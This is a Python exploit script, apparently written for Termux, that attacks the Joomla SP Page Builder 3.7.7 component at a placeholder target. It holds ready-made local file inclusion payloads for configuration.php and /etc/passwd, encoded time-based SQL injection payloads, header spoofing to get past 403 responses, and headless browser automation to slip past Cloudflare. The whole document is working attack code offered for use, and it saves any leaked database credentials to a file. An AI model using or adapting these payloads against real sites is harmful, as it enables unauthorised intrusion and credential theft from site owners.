#!/usr/bin/env python3
import os
import shutil
import time
import requests
from selenium import webdriver
from selenium.webdriver.common.by import By
from selenium.webdriver.support.ui import WebDriverWait
from selenium.webdriver.chrome.options import Options
from selenium.webdriver.chrome.service import Service

# --- Configuration ---
TARGET_URL = "https://target.co/index.php?option=com_sppagebuilder&view=ajax&format=json&callback=addon"
BASE_URL = "https://target.co"

# --- Payloads ---
LFI_PAYLOADS = [
    "../../../../../../configuration.php",
    "%252e%252e%252f%252e%252e%252f%252e%252e%252fetc%252fpasswd",
    "....//....//....//....//etc/passwd",
    "..%252f..%252f..%252f..%252fetc%252fpasswd",
    "../../configuration.php",
]

SQLI_PAYLOADS = [
    "IF(1=1/**/ ,/**/SLEEP(5),1)",
    "IF(1=1%09,SLEEP(5),1)",
    "IF(1=1%0a,SLEEP(5),1)",
    "(SELECT/**/1/**/FROM/**/(SELECT/**/COUNT(*)/**/FROM/**/information_schema.columns/**/A,information_schema.columns/**/B)x)",
    "ASC, IF(ASCII(SUBSTRING((SELECT VERSION()),1,1))>64, SLEEP(2), 1)",
    "ASC,/**/IF(1=1,/**/SLEEP(5),/**/1)",
    "%2541%2553%2543%252C%2520%2549%2546%2528%2531%253D%2531%252C%2520%2553%254C%2545%2545%2550%2528%2535%2529%252C%2520%2531%2529",
    "ASC, IF(1=1, /*!50000SLEEP*/(5), 1)",
    "%2541%2553%2543%252C%2520%2549%2546%2528%2531%253D%2531%252C%2520%2553%254C%2545%2545%2550%2528%2535%2529%252C%2520%2531%2529"
]

DEFAULT_HEADERS = {
    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
    "X-Requested-With": "XMLHttpRequest",
    "Content-Type": "application/x-www-form-urlencoded",
}

BYPASS_HEADERS = {
    "X-Original-URL": "",
    "X-Custom-IP-Authorization": "127.0.0.1",
    "X-Forwarded-For": "127.0.0.1",
    "X-rewrite-url": "",
    "X-Host": "127.0.0.1",
    "X-Forwarded-Host": "127.0.0.1",
}


def find_chromium_binary():
    """Locate the Chromium executable in Termux."""
    candidates = [
        shutil.which("chromium"),
        shutil.which("chromium-browser"),
        shutil.which("chrome"),
        shutil.which("google-chrome"),
        "/data/data/com.termux/files/usr/bin/chromium",
        "/data/data/com.termux/files/usr/bin/chromium-browser",
        "/data/data/com.termux/files/usr/lib/chromium/chromium",
        "/data/data/com.termux/files/usr/lib/chromium/chrome",
    ]
    for path in candidates:
        if path and os.path.isfile(path) and os.access(path, os.X_OK):
            return path
    return None


def find_chromedriver_binary():
    """Locate the ChromeDriver executable in Termux."""
    candidates = [
        shutil.which("chromedriver"),
        "/data/data/com.termux/files/usr/bin/chromedriver",
        "/data/data/com.termux/files/usr/lib/chromium/chromedriver",
    ]
    for path in candidates:
        if path and os.path.isfile(path) and os.access(path, os.X_OK):
            return path
    return None


class SPPageBuilderExploiter:
    def __init__(self):
        self.driver = None
        self.session = requests.Session()
        self._cookies = {}
        self.setup_driver()

    def setup_driver(self):
        chrome_options = Options()
        chrome_options.add_argument("--headless=new")
        chrome_options.add_argument("--disable-gpu")
        chrome_options.add_argument("--no-sandbox")
        chrome_options.add_argument("--disable-dev-shm-usage")
        chrome_options.add_argument("--disable-software-rasterizer")
        chrome_options.add_argument(f"user-agent={DEFAULT_HEADERS['User-Agent']}")

        chromium_bin = find_chromium_binary()
        if not chromium_bin:
            raise RuntimeError(
                "Chromium binary not found. Install/reinstall with:\n"
                "    pkg install chromium --force-reinstall\n"
                "Then verify: which chromium"
            )
        chrome_options.binary_location = chromium_bin

        chromedriver_bin = find_chromedriver_binary()
        if not chromedriver_bin:
            raise RuntimeError(
                "ChromeDriver binary not found. Install/reinstall with:\n"
                "    pkg install chromium --force-reinstall\n"
                "Then verify: which chromedriver"
            )
        service = Service(executable_path=chromedriver_bin)

        try:
            self.driver = webdriver.Chrome(service=service, options=chrome_options)
            print("[*] Selenium Driver initialized.")
            print(f"    Chromium:     {chromium_bin}")
            print(f"    ChromeDriver: {chromedriver_bin}")
        except Exception as e:
            print(f"[-] Error initializing Selenium: {e}")
            raise

    def wait_for_cloudflare(self, timeout=15):
        try:
            WebDriverWait(self.driver, timeout).until(
                lambda d: d.execute_script("return document.readyState === 'complete'")
            )
            try:
                spinner = self.driver.find_element(By.CLASS_NAME, "spinner")
                if spinner.is_displayed():
                    time.sleep(5)
            except Exception:
                pass
        except Exception as e:
            print(f"[-] Cloudflare wait error: {e}")

    def get_cookies_from_browser(self):
        self.driver.get(TARGET_URL)
        self.wait_for_cloudflare()
        return {c["name"]: c["value"] for c in self.driver.get_cookies()}

    def _post(self, payload, extra_headers=None):
        headers = DEFAULT_HEADERS.copy()
        if extra_headers:
            headers.update(extra_headers)
        for name, value in self._cookies.items():
            self.session.cookies.set(name, value)
        return self.session.post(
            TARGET_URL,
            data=f"addon[name]={payload}",
            headers=headers,
            timeout=10,
        )

    def exploit_lfi(self):
        print("\n[*] Starting LFI Attack with Selenium + 403 Bypass...")
        self._cookies = self.get_cookies_from_browser()

        for i, payload in enumerate(LFI_PAYLOADS):
            print(f"[*] Trying LFI Payload #{i+1}: {payload[:50]}...")

            try:
                response = self._post(payload)
                status = response.status_code
                result = response.text
            except Exception as e:
                print(f"[-] Request error: {e}")
                continue

            if status == 200 and (
                "<?php" in result
                or "JConfig" in result
                or "db_pass" in result.lower()
            ):
                print(f"[+] LFI Success! Payload: {payload[:50]}")
                print("-" * 40)
                print(result[:500])
                print("-" * 40)
                with open("lfi_result.txt", "w") as f:
                    f.write(result)
                return True

            if status == 403:
                print("[-] Got 403. Trying header bypasses...")
                for header_name, header_val in BYPASS_HEADERS.items():
                    try:
                        resp = self._post(payload, extra_headers={header_name: header_val})
                        if resp.status_code == 200 and (
                            "<?php" in resp.text or "JConfig" in resp.text
                        ):
                            print(f"[+] LFI Success via header '{header_name}'!")
                            print(resp.text[:500])
                            with open("lfi_result.txt", "w") as f:
                                f.write(resp.text)
                            return True
                    except Exception:
                        pass

        return False

    def exploit_sqli(self):
        print("\n[*] Starting SQLi Attack with Selenium + 403 Bypass...")
        self._cookies = self.get_cookies_from_browser()

        for i, payload in enumerate(SQLI_PAYLOADS):
            print(f"[*] Trying SQLi Payload #{i+1}: {payload[:50]}...")

            start_time = time.time()
            try:
                response = self._post(payload)
                elapsed = time.time() - start_time

                if elapsed > 4.5:
                    print(f"[+] Time-Based SQLi Detected! Payload: {payload[:50]}")
                    print(f"    Response time: {elapsed:.2f}s")
                    return True

                body = response.text.lower()
                if (
                    "root@localhost" in body
                    or "mysql" in body
                    or "5.7." in body
                    or "8.0." in body
                ):
                    print(f"[+] Union-Based SQLi Success! Payload: {payload[:50]}")
                    print(response.text[:500])
                    return True
            except requests.exceptions.Timeout:
                print("[+] Timeout detected, possible SQLi!")
                return True
            except Exception as e:
                print(f"[-] Error: {e}")

        return False

    def run(self):
        try:
            print("=" * 50)
            print(" SP Page Builder 3.7.7 Selenium Exploitation Chain ")
            print("=" * 50)

            lfi_success = self.exploit_lfi()
            sqli_success = self.exploit_sqli()

            if lfi_success or sqli_success:
                print("\n[+] EXPLOITATION CHAIN COMPLETED SUCCESSFULLY!")
            else:
                print("\n[-] EXPLOITATION FAILED.")
        except KeyboardInterrupt:
            print("\n[-] Interrupted by user.")
        finally:
            if self.driver:
                self.driver.quit()
                print("[*] Browser closed.")


if __name__ == "__main__":
    try:
        SPPageBuilderExploiter().run()
    except Exception as e:
        print(f"[-] Fatal Error: {e}")
